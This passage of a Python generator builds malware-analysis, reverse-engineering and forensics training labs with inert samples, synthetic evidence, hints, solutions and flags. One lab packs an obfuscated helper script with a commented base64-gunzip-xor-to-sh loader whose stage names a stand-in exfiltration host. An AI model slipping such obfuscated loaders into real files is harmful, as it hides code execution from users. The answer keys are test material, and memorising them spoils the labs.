#!/usr/bin/env python3
"""Specialization completion batch 5: malware analysis, reverse engineering, memory/disk forensics,
incident response, and a cross-specialization investigation (mx-ir1).

Safety: no sample does anything. "Samples" are random bytes with embedded strings, or scripts whose
decoded final stage only prints text. The reverse-engineering programs are small harmless C programs
compiled here with gcc (x86-64) and shipped with listings made by objdump on this machine: on an arm64
phone they are read, not run. Memory and disk evidence is synthetic text in the style of forensic
tools (no image, no acquisition). Fictional people, hosts and reserved addresses.

    python3 labs/spec_labs6.py && python3 labs/cases.py
"""
import base64
import gzip
import hashlib
import io
import json
import os
import random
import subprocess
import tempfile

import evolution_labs as ev
import mixed_labs as mx
import soc_labs as soc
from spec_labs4 import FORM_CHECK, build, code_for, template

IDS = ("ma-01", "ma-02", "ma-03", "re-01", "re-02", "re-03", "re-04", "re-05", "fd-01", "fd-02", "fd-03", "fd-04", "fd-05", "ir-01", "mx-ir1")
T = lambda en, fr: {"en": en, "fr": fr}  # noqa: E731


def blob_with_strings(seed, strings, size=4096):
    r = random.Random(seed)
    data = bytearray(r.randrange(256) for _ in range(size))
    pos = 300
    for s in strings:
        b = s.encode() + b"\x00"
        data[pos:pos + len(b)] = b
        pos += len(b) + r.randint(200, 500)
    return bytes(data)


def compile_c(src, name, funcs):
    """Compiles a harmless C program (x86-64, no PIE, no build id) and returns (binary, listing)."""
    with tempfile.TemporaryDirectory() as d:
        c = os.path.join(d, name + ".c")
        out = os.path.join(d, name)
        open(c, "w").write(src)
        subprocess.run(["gcc", "-O0", "-fno-pie", "-no-pie", "-fno-asynchronous-unwind-tables", "-fno-stack-protector",
                        "-Wl,--build-id=none", "-o", out, c], check=True)
        lst = subprocess.run(["objdump", "-d", "-M", "intel", "--no-show-raw-insn"] + [f"--disassemble={f}" for f in funcs] + [out],
                             capture_output=True, text=True, check=True).stdout
        lst = "\n".join(l for l in lst.splitlines() if l.strip() and not l.startswith(out) and "file format" not in l)
        return open(out, "rb").read(), "# objdump -d -M intel (x86-64), generated when the lab was built\n" + lst + "\n"


# ----------------------------------------------------------------- malware analysis ----

def triage_sample():
    sample = blob_with_strings(901, ["Mozilla/5.0 (Windows NT 10.0) InvoiceHelper/2.3", "http://cdn-invoice-check.example.invalid/gate.php",
                                     "Global\\InvHelperMutex", "C:\\Users\\Public\\inv.dat"])
    ev.write("ma-01", "quarantine/invoice_helper.bin", sample)
    h = hashlib.sha256(sample).hexdigest()
    ev.write("ma-01", "iocs.txt", "# partner feed (fictional)\ndomain stats-sync.example.invalid\ndomain cdn-invoice-check.example.invalid\n"
                                  f"sha256 {'0' * 63}1\nsha256 {h[:-1] + ('0' if h[-1] != '0' else '1')}\n")
    ev.write("ma-01", "README.txt", "An inert training sample (random bytes with embedded text; it cannot run). Triage it statically.\n"
                                    "Which indicator in the sample matches the partner feed? Flag: MOBSEC{<indicator>}.\n")
    ev.lab(id="ma-01", title=T("First triage of a sample", "Premier tri d'un échantillon"), mode="guided", level=3, skills=["malware", "forensics"], tools=["strings"], minutes=10,
           domain="malware", env="files", concepts=["static_triage", "hashes", "strings", "ioc_matching"],
           objective=T("Hash a sample, list its readable strings, and match what you find against an indicator feed.",
                       "Calcule l'empreinte d'un échantillon, liste ses chaînes lisibles et compare-les à un flux d'indicateurs."),
           steps=T(["cd /root/labs/ma-01/files && sha256sum quarantine/invoice_helper.bin: is the hash in iocs.txt?", "strings -n 8 quarantine/invoice_helper.bin",
                    "Which strings look like network indicators?", "grep each against iocs.txt"],
                   ["cd /root/labs/ma-01/files && sha256sum quarantine/invoice_helper.bin : l'empreinte est-elle dans iocs.txt ?", "strings -n 8 quarantine/invoice_helper.bin",
                    "Quelles chaînes ressemblent à des indicateurs réseau ?", "Cherche chacune dans iocs.txt"]),
           hints=T(["Compare the full hash, character by character: near misses are not matches.", "URLs, domains, mutex names and paths are typical strings to note.", "Only one domain from the sample is in the feed."],
                   ["Compare l'empreinte entière, caractère par caractère : presque n'est pas égal.", "URL, domaines, noms de mutex et chemins sont des chaînes typiques à noter.", "Un seul domaine de l'échantillon est dans le flux."]),
           solution=T("sha256sum gives a hash that is not in the feed: one feed entry differs by its last character, a near miss that does not count. strings shows a user agent, a URL on cdn-invoice-check.example.invalid, a mutex name and a file path. The domain is in the partner feed: that matches, and the hash does not (the sample may be a variant). Report both facts: matched domain, unknown hash, plus the other strings as candidate indicators. Nothing was executed.",
                      "sha256sum donne une empreinte absente du flux : une entrée diffère par son dernier caractère, un presque qui ne compte pas. strings montre un agent utilisateur, une URL sur cdn-invoice-check.example.invalid, un nom de mutex et un chemin. Le domaine est dans le flux, pas l'empreinte (variante possible). Rapporte les deux faits et les autres chaînes comme indicateurs candidats. Rien n'a été exécuté."),
           flag="MOBSEC{cdn-invoice-check.example.invalid}")


def behaviour_report():
    cfg = {"campaign": "nightjar-23", "c2": ["relay-a.example.invalid", "relay-b.example.invalid"], "sleep": 900, "persist": "user-crontab"}
    blob = base64.b64encode(json.dumps(cfg).encode()).decode()
    sample = blob_with_strings(902, ["sync-agent 1.0", "CFG:" + blob, "/tmp/.cache/sync-agent", "crontab -l"])
    ev.write("ma-02", "sample/sync-agent.bin", sample)
    report = {"note": "pre-generated synthetic sandbox report; nothing was run for this lab",
              "process_tree": [{"pid": 4100, "name": "sync-agent.bin", "parent": "bash"}, {"pid": 4104, "name": "crontab", "parent": "sync-agent.bin", "args": "crontab /tmp/.c"}],
              "files_written": ["/tmp/.cache/sync-agent", "/tmp/.c"], "dns": ["relay-a.example.invalid"],
              "network": [{"dst": "relay-a.example.invalid", "port": 443, "bytes_out": 412}], "duration_s": 120}
    ev.write("ma-02", "sandbox_report.json", json.dumps(report, indent=1))
    ev.write("ma-02", "README.txt", "An inert sample (it cannot run) and a pre-generated sandbox report. Explain what it would do, and extract its embedded\n"
                                    "configuration. Flag: MOBSEC{<campaign identifier from the configuration>}.\n")
    ev.lab(id="ma-02", title=T("Behaviour and configuration", "Comportement et configuration"), mode="semi-guided", level=5, skills=["malware", "crypto"], tools=["strings", "jq"], minutes=20,
           domain="malware", env="files", concepts=["sandbox_report", "process_tree", "persistence_indicators", "config_extraction"],
           objective=T("Correlate a behavioural report with static strings and extract a sample's embedded configuration without running it.",
                       "Corrèle un rapport de comportement avec les chaînes statiques et extrais la configuration embarquée sans exécuter l'échantillon."),
           steps=T(["jq . sandbox_report.json: processes, files, network", "strings sample/sync-agent.bin: which string looks like stored data?", "Decode it (it is a common text encoding) and read the fields",
                    "Which fields explain the report (persistence, contact, interval)?"],
                   ["jq . sandbox_report.json : processus, fichiers, réseau", "strings sample/sync-agent.bin : quelle chaîne ressemble à des données stockées ?", "Décode-la (un encodage texte courant) et lis les champs",
                    "Quels champs expliquent le rapport (persistance, contact, intervalle) ?"]),
           hints=T(["The report says what happened; the sample says why.", "A long string after a short prefix is often an embedded configuration.", "The configuration is base64 JSON."],
                   ["Le rapport dit ce qui s'est passé ; l'échantillon dit pourquoi.", "Une longue chaîne après un court préfixe est souvent une configuration embarquée.", "La configuration est du JSON en base64."]),
           solution=T("The report shows the sample writing /tmp/.cache/sync-agent and /tmp/.c, starting crontab with /tmp/.c (persistence through the user's crontab) and contacting relay-a.example.invalid on 443. strings shows CFG: followed by base64; decoded it is JSON: campaign nightjar-23, two relays (only relay-a was seen in the sandbox, relay-b is a fallback worth blocking too), sleep 900 s, persist user-crontab. Static extraction completes the dynamic view: indicators for detection are both relays, the file paths and a crontab change by a non-admin process.",
                      "Le rapport montre l'écriture de /tmp/.cache/sync-agent et /tmp/.c, crontab lancé avec /tmp/.c (persistance par la crontab) et un contact vers relay-a.example.invalid en 443. strings montre CFG: suivi de base64 ; décodé c'est du JSON : campagne nightjar-23, deux relais (seul relay-a vu en bac à sable, relay-b est un repli à bloquer aussi), sommeil 900 s, persistance crontab. L'extraction statique complète la vue dynamique."),
           flag="MOBSEC{nightjar-23}")


def layered_script():
    final = ("#!/bin/sh\n# MOBSEC training sample: final stage, inert. It only prints what a real one might do.\n"
             'echo "would stage /tmp/.s.tgz and send it to sink.paperwork-cdn.example.invalid"\n')
    x = bytes(b ^ 0x2A for b in final.encode())[::-1]
    gz = io.BytesIO()
    with gzip.GzipFile(filename="", mode="wb", fileobj=gz, mtime=0) as g:
        g.write(x)
    layer = base64.b64encode(gz.getvalue()).decode()
    script = ("#!/bin/sh\n# 'printer driver helper' (training sample, inert)\n"
              f"D='{layer}'\n"
              "# k=42; r=1\n# echo \"$D\" | base64 -d | gunzip | (reverse) | (xor k) | sh\necho ok\n")
    ev.write("ma-03", "sample/print_helper.sh", script)
    ev.write("ma-03", "sandbox_timeline.txt", "Pre-generated synthetic timeline (nothing run for this lab):\n09:01:02 print_helper.sh started by user\n"
                                              "09:01:03 DNS query sink.paperwork-cdn.example.invalid (NXDOMAIN in the sandbox)\n09:01:03 process exited\n")
    ev.write("ma-03", "README.txt", "A script found on a workstation (inert training sample) and a pre-generated sandbox timeline. What is the destination the\n"
                                    "final stage names? Flag: MOBSEC{<host>}.\n")
    ev.lab(id="ma-03", title=T("Layers", "Couches"), mode="unguided", level=7, skills=["malware", "programming"], tools=["python3"], minutes=25,
           domain="malware", env="files", concepts=["obfuscation_layers", "static_deobfuscation", "behaviour_correlation"],
           objective=T("Peel several layers of encoding statically and connect the decoded stage with the behavioural timeline.",
                       "Retire plusieurs couches d'encodage statiquement et relie l'étape décodée à la chronologie de comportement."),
           steps={}, hints=T(["Never pipe a decoded stage into a shell: write each layer to a file and look at it.", "The comments describe the order of the layers.",
                              "After decompressing, the bytes are reversed and then combined with one constant byte."],
                             ["Ne donne jamais une étape décodée à un shell : écris chaque couche dans un fichier et regarde-la.", "Les commentaires décrivent l'ordre des couches.",
                              "Après décompression, les octets sont inversés puis combinés avec un octet constant."]),
           solution=T("The variable D is base64; decoded it is gzip; decompressed, the bytes are reversed; reversing them back and XOR-ing each with 42 gives the final shell stage, which only echoes that it would stage /tmp/.s.tgz and send it to sink.paperwork-cdn.example.invalid. The sandbox timeline shows the DNS query for that host one second after start, so static and dynamic evidence agree. Each layer only hides the next; none needed execution to understand. Indicators: the host, the staging path, the script name, and the pattern of a 'helper' script with a large encoded variable.",
                      "La variable D est du base64 ; décodée c'est du gzip ; décompressée, les octets sont inversés ; en les remettant dans l'ordre et en faisant un XOR avec 42, on obtient l'étape finale, qui affiche seulement qu'elle préparerait /tmp/.s.tgz et l'enverrait vers sink.paperwork-cdn.example.invalid. La chronologie montre la requête DNS vers cet hôte une seconde après le démarrage : statique et dynamique concordent."),
           flag="MOBSEC{sink.paperwork-cdn.example.invalid}")


# --------------------------------------------------------------- reverse engineering ----

RE1 = r'''#include <stdio.h>
#include <string.h>
/* A harmless training program: prints a checksum of its argument. */
unsigned compute_checksum(const char *s) { unsigned t = 0; while (*s) t += (unsigned char)*s++; return t; }
int main(int argc, char **argv) {
    if (argc < 2) { puts("usage: checksum-tool TEXT"); return 1; }
    printf("checksum-tool 1.2: %u\n", compute_checksum(argv[1]));
    return 0;
}
'''
RE2 = r'''#include <stdio.h>
/* A harmless training program: a small string score. */
unsigned score(const char *s) { unsigned h = 7; while (*s) { h = h * 31 + (unsigned char)*s; s++; } return h & 0xffff; }
int main(int argc, char **argv) { if (argc > 1) printf("%u\n", score(argv[1])); return 0; }
'''
RE4_V1 = r'''#include <stdio.h>
#include <string.h>
/* Harmless training program, version 1: copies a field into a record. */
struct rec { char name[64]; int kind; };
int parse_field(struct rec *r, const char *f, unsigned len) { memcpy(r->name, f, len); r->name[len] = 0; r->kind = 1; return 0; }
int main(void) { struct rec r; return parse_field(&r, "demo", 4); }
'''
RE4_V2 = r'''#include <stdio.h>
#include <string.h>
/* Harmless training program, version 2 of the same function. */
struct rec { char name[64]; int kind; };
int parse_field(struct rec *r, const char *f, unsigned len) { if (len > 48) return -1; memcpy(r->name, f, len); r->name[len] = 0; r->kind = 2; return 0; }
int main(void) { struct rec r; return parse_field(&r, "demo", 4); }
'''
RE5 = r'''#include <stdio.h>
#include <string.h>
#include <pwd.h>
#include <unistd.h>
/* Harmless training program: a fictional "telemetry agent". It never opens a network connection;
   send_report only prints what it would send. */
static const char *HOST = "telemetry.vendor.example.invalid";
static const int INTERVAL = 3600;
void collect_uptime(char *out) { strcpy(out, "uptime=123456"); }
void collect_version(char *out) { strcpy(out, "version=4.2"); }
void collect_local_accounts(char *out) { struct passwd *p; strcpy(out, "local_accounts="); while ((p = getpwent())) { strcat(out, p->pw_name); strcat(out, ","); if (strlen(out) > 200) break; } endpwent(); }
void build_payload(char *buf) { char a[64], b[64], c[256]; collect_uptime(a); collect_version(b); collect_local_accounts(c); sprintf(buf, "%s&%s&%s", a, b, c); }
void send_report(const char *buf) { printf("would send to %s every %d s: %s\n", HOST, INTERVAL, buf); }
int main(void) { char buf[512]; build_payload(buf); send_report(buf); return 0; }
'''


def re_beginner():
    binary, lst = compile_c(RE1, "checksum-tool", ["main"])
    ev.write("re-01", "checksum-tool", binary, mode=0o755)
    ev.write("re-01", "listing_main.txt", lst)
    ev.write("re-01", "README.txt", "A harmless compiled training program (x86-64) and the disassembly of its main function. Which of the program's own\n"
                                    "functions does main call to compute its result? Flag: MOBSEC{<function name>}.\n")
    ev.lab(id="re-01", title=T("A first look inside a program", "Un premier regard dans un programme"), mode="guided", level=3, skills=["reversing", "programming"], tools=["strings"], minutes=10,
           domain="reverse-engineering", env="files", concepts=["elf_header", "symbols", "strings", "call_instruction"],
           objective=T("Identify a compiled program's format, strings and functions, and read which function main calls.",
                       "Identifie le format, les chaînes et les fonctions d'un programme compilé, et lis quelle fonction main appelle."),
           steps=T(["cd /root/labs/re-01/files && file checksum-tool", "readelf -h checksum-tool | grep -E 'Class|Machine|Entry'", "strings checksum-tool | grep -i checksum",
                    "readelf -s checksum-tool | grep FUNC; then read listing_main.txt: which call is not a library function (puts, printf)?"],
                   ["cd /root/labs/re-01/files && file checksum-tool", "readelf -h checksum-tool | grep -E 'Class|Machine|Entry'", "strings checksum-tool | grep -i checksum",
                    "readelf -s checksum-tool | grep FUNC ; puis lis listing_main.txt : quel appel n'est pas une fonction de bibliothèque (puts, printf) ?"]),
           hints=T(["readelf reads the header whatever the processor; objdump listings show instructions.", "call <name> in the listing names the function called.",
                    "puts@plt and printf@plt are library functions; the other call is the program's own."],
                   ["readelf lit l'en-tête quel que soit le processeur ; les listings objdump montrent les instructions.", "call <nom> dans le listing nomme la fonction appelée.",
                    "puts@plt et printf@plt sont des fonctions de bibliothèque ; l'autre appel est une fonction du programme."]),
           solution=T("file and readelf show a 64-bit ELF for x86-64 with its entry point; strings shows the usage message and 'checksum-tool 1.2: %u'. The symbol table lists main and compute_checksum. In main's listing, after the argument count check, main loads argv[1] and calls compute_checksum, then printf with the result; puts and printf come through the PLT (the dynamic library). Reading calls and strings is the first map of an unknown program.",
                      "file et readelf montrent un ELF 64 bits x86-64 et son point d'entrée ; strings montre le message d'usage et « checksum-tool 1.2: %u ». La table des symboles liste main et compute_checksum. Dans le listing de main, après la vérification du nombre d'arguments, main charge argv[1] et appelle compute_checksum, puis printf ; puts et printf passent par la PLT (bibliothèque dynamique)."),
           flag="MOBSEC{compute_checksum}")


def re_developing():
    binary, lst = compile_c(RE2, "score", ["score"])
    ev.write("re-02", "score", binary, mode=0o755)
    ev.write("re-02", "listing_score.txt", lst)
    ev.write("re-02", "README.txt", "A harmless training program and the disassembly of its score function. Work out what score(\"AB\") returns, by reading\n"
                                    "the code (on an arm64 phone the x86-64 binary cannot run). Flag: MOBSEC{<decimal value>}.\n")
    ev.lab(id="re-02", title=T("Read a loop", "Lire une boucle"), mode="semi-guided", level=4, skills=["reversing", "programming"], tools=["strings"], minutes=15,
           domain="reverse-engineering", env="files", concepts=["disassembly", "loops", "constants", "data_flow"],
           objective=T("Read a function's disassembly: its initial value, loop, arithmetic and return value.", "Lis le désassemblage d'une fonction : valeur initiale, boucle, calcul et valeur de retour."),
           steps=T(["Find the value stored in the accumulator before the loop", "Find the operations applied per character (shl, sub, add): what single multiplication do they make?", "Find what happens to the result before ret",
                    "Compute it by hand or with python3 for the two characters"],
                   ["Trouve la valeur mise dans l'accumulateur avant la boucle", "Trouve les opérations appliquées à chaque caractère (shl, sub, add) : quelle multiplication font-elles ?", "Trouve ce qui arrive au résultat avant ret",
                    "Calcule-le à la main ou avec python3 pour les deux caractères"]),
           hints=T(["Compilers replace multiplications by shifts: shl x,5 is x×32.", "x×32 − x = x×31; movzx eax,BYTE PTR loads one character.", "movzx eax,ax keeps only the low 16 bits."],
                   ["Les compilateurs remplacent les multiplications par des décalages : shl x,5 vaut x×32.", "x×32 − x = x×31 ; movzx eax,BYTE PTR charge un caractère.", "movzx eax,ax ne garde que les 16 bits faibles."]),
           solution=T("The function starts the accumulator at 7, then for each byte computes h×32 − h (shl eax,5 then sub: the compiler's way of writing h×31) and adds the byte; at the end movzx eax,ax keeps the low 16 bits. For 'AB': 7×31+65 = 282, 282×31+66 = 8808, 8808 & 0xffff = 8808. Reading constants, the loop condition (test of the current byte) and the final mask is how you recover an algorithm without source.",
                      "La fonction démarre l'accumulateur à 7, puis pour chaque octet calcule h×32 − h (shl eax,5 puis sub : la façon du compilateur d'écrire h×31) et ajoute l'octet ; à la fin movzx eax,ax garde les 16 bits faibles. Pour « AB » : 7×31+65 = 282, 282×31+66 = 8808, 8808 & 0xffff = 8808."),
           flag="MOBSEC{8808}")


RE3_SRC = '''def route(ticket):
    """Harmless training function: decides which queue a support ticket goes to."""
    code = ticket.strip().upper()
    if len(code) < 6:
        return "invalid"
    if code.startswith("MX"):
        digits = sum(int(c) for c in code if c.isdigit())
        if digits % 2 == 0:
            return "priority-" + str(digits)
        return "standard-" + str(digits)
    if code.endswith("Q"):
        return "quality"
    return "general"
'''


def re_intermediate():
    import dis as _dis
    ns = {}
    exec(compile(RE3_SRC, "route.py", "exec"), ns)  # local, harmless function used only to produce the listing and the tests
    buf = io.StringIO()
    _dis.dis(ns["route"], file=buf)
    import re as _re
    listing = _re.sub(r" at 0x[0-9a-f]+", "", buf.getvalue())  # memory addresses change on every run
    tests = ["AB12", "MX-1234", "MX-1235-A", "ZZ-9000-Q", "HELLO-WORLD"]
    ev.write("re-03", "route_dis.txt", "# python3 -m dis listing of route(ticket), generated when the lab was built (source not provided)\n" + listing)
    ev.write("re-03", "tests.txt", "".join(f"route({t!r}) -> {ns['route'](t)!r}\n" for t in tests))
    ev.write("re-03", "README.txt", "The bytecode listing of a harmless routing function and five observed input/output pairs. Reconstruct its logic.\n"
                                    "What does route('mx-4471-q') return? Flag: MOBSEC{<the returned text>}.\n")
    ev.lab(id="re-03", title=T("Rebuild the logic", "Reconstruire la logique"), mode="semi-guided", level=5, skills=["reversing", "programming"], tools=[], minutes=20,
           domain="reverse-engineering", env="files", concepts=["bytecode", "control_flow", "conditions", "test_evidence"],
           objective=T("Reconstruct a function's branches and transformations from its bytecode, checked against observed behaviour.",
                       "Reconstruis les branches et transformations d'une fonction depuis son bytecode, vérifiées sur le comportement observé."),
           steps=T(["Read route_dis.txt top to bottom: what is done to the input first?", "List each comparison and where its jump goes", "Check your reconstruction against every line of tests.txt",
                    "Apply it to 'mx-4471-q', paying attention to the order of the checks"],
                   ["Lis route_dis.txt de haut en bas : que fait-on d'abord à l'entrée ?", "Liste chaque comparaison et où va son saut", "Vérifie ta reconstruction sur chaque ligne de tests.txt",
                    "Applique-la à « mx-4471-q », en faisant attention à l'ordre des tests"]),
           hints=T(["The input is normalised before any test.", "The checks happen in a fixed order; the first one that matches decides.", "Only the digits are summed; the parity chooses the label."],
                   ["L'entrée est normalisée avant tout test.", "Les tests se font dans un ordre fixe ; le premier qui correspond décide.", "Seuls les chiffres sont additionnés ; la parité choisit l'étiquette."]),
           solution=T("route strips and upper-cases the ticket; under 6 characters it returns 'invalid'. If it starts with MX, it sums the digits: even gives 'priority-<sum>', odd 'standard-<sum>'. Otherwise ending in Q gives 'quality', else 'general'. 'mx-4471-q' becomes 'MX-4471-Q': it starts with MX, so the Q rule is never reached (order matters); 4+4+7+1 = 16, even: 'priority-16'. The tests confirm each branch.",
                      "route nettoie et met en majuscules ; sous 6 caractères, « invalid ». Si ça commence par MX, il additionne les chiffres : pair donne « priority-<somme> », impair « standard-<somme> ». Sinon, finir par Q donne « quality », sinon « general ». « mx-4471-q » devient « MX-4471-Q » : commence par MX, donc la règle Q n'est jamais atteinte ; 4+4+7+1 = 16, pair : « priority-16 »."),
           flag="MOBSEC{priority-16}")


def re_advanced():
    b1, l1 = compile_c(RE4_V1, "parser-v1", ["parse_field"])
    b2, l2 = compile_c(RE4_V2, "parser-v2", ["parse_field"])
    ev.write("re-04", "v1/parser", b1, mode=0o755)
    ev.write("re-04", "v2/parser", b2, mode=0o755)
    ev.write("re-04", "v1/parse_field.txt", l1)
    ev.write("re-04", "v2/parse_field.txt", l2)
    ev.write("re-04", "README.txt", "Two builds of the same harmless program and the disassembly of one function in each. The vendor's notes say only\n"
                                    "'robustness improvements'. What is the largest length the new version accepts? Flag: MOBSEC{<decimal>}.\n")
    ev.lab(id="re-04", title=T("What changed between builds?", "Qu'est-ce qui a changé entre deux builds ?"), mode="unguided", level=7, skills=["reversing", "programming"], tools=["strings"], minutes=20,
           domain="reverse-engineering", env="files", concepts=["binary_diffing", "bounds_check", "compiler_output"],
           objective=T("Compare two builds of a function and explain the behavioural difference the vendor did not document.",
                       "Compare deux builds d'une fonction et explique la différence de comportement non documentée."),
           steps={}, hints=T(["Diff the two listings; ignore address differences, look at new instructions.", "A comparison followed by a conditional jump to an early return is a new check.",
                              "jbe jumps to the copy only if the length is at most the constant; otherwise -1 is returned."],
                             ["Compare les deux listings ; ignore les adresses, cherche les nouvelles instructions.", "Une comparaison suivie d'un saut vers un retour anticipé est un nouveau contrôle.",
                              "jbe saute vers la copie seulement si la longueur est au plus la constante ; sinon -1 est renvoyé."]),
           solution=T("Version 2 adds a comparison of the length argument with 0x30 and a jump (jbe) that skips a 'return -1' path, before memcpy: lengths above 48 are rejected, 48 and below are copied. Version 1 copied any length into a 64-byte field, so lengths of 64 or more overflowed the record. The other change (kind set to 2 instead of 1) is a value change, not a safety one. Binary diffing turns 'robustness improvements' into a precise statement: the patch adds a bound of 48.",
                      "La version 2 ajoute une comparaison de la longueur avec 0x30 et un saut (ja) vers un chemin qui renvoie -1 avant memcpy : au-delà de 48 c'est refusé, 48 et moins est copié. La version 1 copiait n'importe quelle longueur dans un champ de 64 octets. L'autre changement (kind à 2 au lieu de 1) n'est pas lié à la sécurité."),
           flag="MOBSEC{48}")


def re_professional():
    binary, lst = compile_c(RE5, "telemetry-agent", ["main", "build_payload", "collect_local_accounts", "send_report"])
    ev.write("re-05", "telemetry-agent", binary, mode=0o755)
    ev.write("re-05", "listings.txt", lst)
    ev.write("re-05", "vendor_datasheet.txt", "TelemetryAgent 4.2 (fictional vendor): sends uptime and product version to the vendor once per hour.\n")
    ev.write("re-05", "analysis_report.md", template("Program analysis report", [("Scope and method", "what you analysed and with which tools"),
                                                                                ("Significant functions", "each function and its role, with the evidence (address, instruction, string)"),
                                                                                ("Behaviour", "what the program collects, where it would send it, how often"),
                                                                                ("Discrepancies", "what differs from the vendor's datasheet"), ("Recommendation", "what the organisation should do")]))
    ev.write("re-05", "form_check.py", FORM_CHECK)
    ev.write("re-05", "README.txt", "Procurement asks whether a vendor's agent (a harmless fictional program, x86-64) does only what its datasheet says.\n"
                                    "Deliverables: checkpoints in the app; analysis_report.md (python3 form_check.py analysis_report.md 'Scope and method'\n"
                                    "'Significant functions' Behaviour Discrepancies Recommendation). Flag: MOBSEC{<name of the undeclared data field>}.\n")
    ev.lab(id="re-05", title=T("Does it do what it says?", "Fait-il ce qu'il annonce ?"), mode="unguided", level=7, skills=["reversing", "programming"], tools=["strings"], minutes=40,
           domain="reverse-engineering", env="files", simulation=True, concepts=["function_identification", "behaviour_reconstruction", "evidence_based_report"],
           objective=T("Analyse an unfamiliar program, identify its significant functions, reconstruct what it collects and sends, and report against its documentation.",
                       "Analyse un programme inconnu, identifie ses fonctions importantes, reconstruis ce qu'il collecte et envoie, et compare à sa documentation."),
           steps={}, hints=T(["Start with the readable text and the list of functions, then follow main's calls.", "One function assembles the message from several collectors.",
                              "Compare each collector with the datasheet."],
                             ["Commence par le texte lisible et la liste des fonctions, puis suis les appels de main.", "Une fonction assemble le message à partir de plusieurs collecteurs.",
                              "Compare chaque collecteur à la fiche technique."]),
           solution=T("main calls build_payload then send_report. build_payload calls collect_uptime, collect_version and collect_local_accounts and formats them with '%s&%s&%s'. collect_local_accounts loops over getpwent and appends every account name: the agent collects the system's user list, which the datasheet does not declare. send_report formats the destination telemetry.vendor.example.invalid and the 3600-second interval (it only prints in this training build). Report: undeclared collection of account names (privacy and reconnaissance value); recommend asking the vendor, blocking the agent's egress until clarified, and a configuration that disables the user collector.",
                      "main appelle build_payload puis send_report. build_payload appelle collect_uptime, collect_version et collect_local_accounts et les met en forme avec « %s&%s&%s ». collect_local_accounts parcourt getpwent et ajoute chaque nom de compte : l'agent collecte la liste des utilisateurs, non déclarée. send_report formate la destination telemetry.vendor.example.invalid et l'intervalle de 3600 s. Recommandation : interroger l'éditeur, bloquer ses sorties en attendant, désactiver ce collecteur."),
           flag="MOBSEC{local_accounts}",
           stages=[mx.stage("builder", "Which function assembles the data that is sent?", "Quelle fonction assemble les données envoyées ?", ["build_payload"]),
                   mx.stage("where", "Where would it send it? (host)", "Où l'enverrait-il ? (hôte)", ["telemetry.vendor.example.invalid"]),
                   mx.stage("often", "How often? (seconds)", "À quelle fréquence ? (secondes)", ["3600"])])


# ------------------------------------------------------------- memory/disk forensics ----

def fs_timeline():
    rows = [("/home/rania/Documents/budget.xlsx", 48211, "13:40:02", "14:03:30", "13:40:02", "2026-11-02 10:00:00"),
            ("/home/rania/.bash_history", 812, "14:09:55", "14:09:55", "14:09:55", "2026-09-01 08:00:00"),
            ("/tmp/.x.sh", 377, "14:05:12", "14:05:40", "14:05:12", "14:05:12"),
            ("/tmp/report.tmp", 1024, "14:06:01", "14:06:01", "14:06:01", "14:06:01"),
            ("/home/rania/.ssh/authorized_keys", 402, "09:12:00", "14:01:00", "09:12:00", "2026-05-20 09:00:00")]
    ev.write("fd-01", "bodyfile.csv", "path,size,mtime,atime,ctime,crtime\n" + "".join(",".join(map(str, r)) + "\n" for r in rows))
    ev.write("fd-01", "auth_excerpt.log", "Dec 16 14:02:41 srv sshd[901]: Accepted password for rania from 198.51.100.50 port 51122 ssh2\n")
    ev.write("fd-01", "times.txt", "mtime  content last modified\natime  last read (often unreliable)\nctime  metadata (inode) last changed\ncrtime creation (birth) time\n"
                                   "Times without a date are 2026-12-16, UTC.\n")
    ev.write("fd-01", "README.txt", "A synthetic file-metadata export (bodyfile style) and one login line. Which file was created first after that login?\n"
                                    "Flag: MOBSEC{<file name, without its folder>}.\n")
    ev.lab(id="fd-01", title=T("Times on a filesystem", "Les heures d'un système de fichiers"), mode="guided", level=3, skills=["forensics"], tools=[], minutes=10,
           domain="forensics", env="synthetic", concepts=["mac_times", "timeline", "creation_time"],
           objective=T("Read file timestamps, tell modification, access, change and creation times apart, and place files on a timeline around a login.",
                       "Lis les horodatages des fichiers, distingue modification, accès, changement et création, et place les fichiers sur une chronologie autour d'une connexion."),
           steps=T(["cd /root/labs/fd-01/files && cat times.txt auth_excerpt.log", "tr , '\\t' < bodyfile.csv", "Which time says when a file came into existence?",
                    "Sort the files created on Dec 16 after the login time"],
                   ["cd /root/labs/fd-01/files && cat times.txt auth_excerpt.log", "tr , '\\t' < bodyfile.csv", "Quelle heure dit quand un fichier est apparu ?",
                    "Trie les fichiers créés le 16 décembre après l'heure de connexion"]),
           hints=T(["Creation is crtime; mtime changes every time content is written.", "Files created long ago can still be modified today.", "Two files were born after 14:02:41; take the earlier."],
                   ["La création, c'est crtime ; mtime change à chaque écriture.", "Un fichier créé il y a longtemps peut être modifié aujourd'hui.", "Deux fichiers sont nés après 14:02:41 ; prends le plus tôt."]),
           solution=T("The login is at 14:02:41. By creation time (crtime) only /tmp/.x.sh (14:05:12) and /tmp/report.tmp (14:06:01) were born after it; .x.sh is first, a hidden script in /tmp minutes after a password login. authorized_keys was changed at 14:01 (ctime, before the login: worth a question of its own), budget.xlsx was read at 14:03 (atime, weak evidence) and .bash_history was written at 14:09. A timeline uses each time for what it means.",
                      "La connexion est à 14:02:41. Par heure de création (crtime), seuls /tmp/.x.sh (14:05:12) et /tmp/report.tmp (14:06:01) sont nés après ; .x.sh est le premier, un script caché dans /tmp quelques minutes après une connexion par mot de passe. authorized_keys a changé à 14:01 (ctime, avant la connexion : une question à part), budget.xlsx a été lu à 14:03 (atime, preuve faible)."),
           flag="MOBSEC{.x.sh}")


def deleted_files():
    inodes = [("1201", "notes.txt", "no", "512", "-"), ("1202", "draft.docx", "no", "20480", "-"), ("1207", "stage.tgz", "yes", "2048", "14:21:40"),
              ("1209", "cache.db", "no", "8192", "-"), ("1212", "x.conf", "yes", "88", "14:22:05")]
    ev.write("fd-02", "inode_table.csv", "inode,name,deleted,size,dtime\n" + "".join(",".join(r) + "\n" for r in inodes))
    ev.write("fd-02", "carved/block_0442.bin", blob_with_strings(905, ["# x.conf", "relay=archive-drop.example.invalid", "MOBSEC{deleted_but_carved}"], size=512))
    ev.write("fd-02", "carved/block_0510.bin", blob_with_strings(906, ["PK", "invoice_2026.pdf"], size=512))
    ev.write("fd-02", "carve_map.txt", "block 0442 -> inode 1212 (by size and journal entry)\nblock 0510 -> unallocated, no inode match\n")
    ev.write("fd-02", "README.txt", "A synthetic inode table and carved blocks from a filesystem (no image is included). Find what the deleted\n"
                                    "configuration file contained. The flag is written in it.\n")
